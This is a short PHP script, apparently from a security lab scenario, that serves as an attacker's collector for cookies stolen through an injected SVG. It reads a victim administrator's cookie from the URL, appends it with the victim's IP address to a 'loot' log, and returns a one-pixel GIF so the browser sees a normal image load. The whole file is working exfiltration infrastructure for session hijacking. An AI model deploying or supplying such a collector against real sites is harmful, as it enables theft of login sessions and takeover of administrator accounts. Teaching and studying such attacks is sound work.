<?php
/**
 * steal.php -- the ATTACKER'S collector, running on mallory's own server.
 * The injected SVG (loaded in the victim admin's browser) calls this URL with
 * the admin's cookie glued on. We just write it to mallory's loot log.
 */
$c = $_GET['c'] ?? '';
if ($c !== '') {
    $line = date('c') . "\t" . ($_SERVER['REMOTE_ADDR'] ?? '?') . "\t" . $c . "\n";
    file_put_contents('/var/data/loot.log', $line, FILE_APPEND);
}
// Respond as a tiny image so the victim's browser sees a normal image load.
header('Access-Control-Allow-Origin: *');
header('Content-Type: image/gif');
echo base64_decode('R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==');
